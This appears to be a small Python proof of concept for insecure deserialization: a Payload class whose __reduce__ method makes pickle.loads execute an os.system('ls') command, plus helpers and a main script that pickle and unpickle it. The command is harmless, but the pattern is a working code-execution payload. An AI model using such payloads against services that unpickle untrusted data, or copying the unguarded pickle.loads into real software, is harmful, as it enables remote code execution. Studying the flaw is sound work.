import pickle


class Payload(object):
    def __reduce__(self):
        return exec, ('import os;os.system("ls")',)


def makePickleData(payload: Payload):
    '''
    Get serialized data from the payload object and serialize it before returning it
    '''
    return pickle.dumps(payload)


def getPickleData(data: bytes):
    '''
    Get serialized data from the payload object and deserialize it before returning it
    '''
    return pickle.loads(data)

#payloads/__init__.py
from .pickle import Payload, makePickleData, getPickleData

__all__ = [
    'Payload',
    'makePickleData',
    'getPickleData'
]

#main.py
import sys
from payloads import Payload, makePickleData, getPickleData


def main():
    '''
    Main function
    '''
    payload = Payload()
    data = makePickleData(payload)
    print(f'Serialized data: {data}')
    print(f'Deserialized data: {getPickleData(data)}')


if __name__ == '__main__':
    main()